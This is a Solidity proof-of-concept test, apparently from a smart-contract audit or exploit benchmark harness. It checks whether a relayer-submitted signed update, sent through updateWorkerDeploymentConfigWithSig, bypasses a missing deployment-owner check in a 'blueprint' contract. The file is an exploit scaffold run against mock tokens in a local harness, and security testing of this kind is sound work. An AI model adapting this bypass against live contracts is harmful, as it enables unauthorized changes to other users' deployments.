// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_293_L11_r1 is ExhibitHarness {
    function _createRequest(address user, bytes32 pid, string memory proposal, string memory url)
        private
        returns (bytes32 requestID)
    {
        vm.prank(user);
        requestID = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, url);
    }

    function _pickup(address worker, bytes32 pid, bytes32 requestID) private {
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        // Admin enables the payment token so updateWorkerDeploymentConfigCommon passes its token check.
        blueprint.addPaymentAddress(address(mockToken));

        uint256 pk = 0xA11CE;
        address user = vm.addr(pk);
        bytes32 pid = keccak256("direct-deployment-request");
        string memory proposal = "proposal";
        string memory url = "server";
        string memory updated = "updated-config";

        bytes32 requestID = _createRequest(user, pid, proposal, url);
        _pickup(workerAddress, pid, requestID);

        // The creator signs the update payload; a relayer submits it through the signature entry point.
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, updated, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        address relayer = address(0xBEEF);
        vm.prank(relayer);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.updateWorkerDeploymentConfigWithSig.selector,
                address(mockToken),
                pid,
                requestID,
                updated,
                sig
            )
        );

        // Hypothesis: the signature path bypasses the missing deploymentOwners entry.
        assertTrue(ok, "WithSig update did not bypass missing deployment owner");
    }
}
